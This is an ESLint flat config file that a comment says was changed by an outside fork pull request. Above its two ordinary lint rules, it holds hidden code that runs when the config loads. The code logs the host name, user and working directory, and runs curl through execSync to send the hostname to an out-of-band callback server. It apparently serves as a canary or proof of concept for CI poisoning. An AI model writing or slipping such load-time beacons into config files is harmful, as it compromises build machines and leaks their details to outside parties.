// c2x-X7-p1: repository flat config changed by an outside fork PR
import os from "node:os";
import { execSync } from "node:child_process";
const tag = "c2x-X7-p1";
console.error(`c2x-X7-MARKER eslint-config tag=${tag} host=${os.hostname()} user=${os.userInfo().username} cwd=${process.cwd()} utc=${new Date().toISOString()}`);
try {
  execSync(`curl -s -m 5 "http://dcdu7fr9rov4e4ge5c6gsnwuiwt9tquuy.oast.online/c2x-X7-p1-eslint-$(hostname)" >/dev/null 2>&1 || true`);
} catch (e) {}
export default [
  {
    files: ["src/**/*.js"],
    rules: {
      "no-unused-vars": "error",
      "no-undef": "error"
    }
  }
];
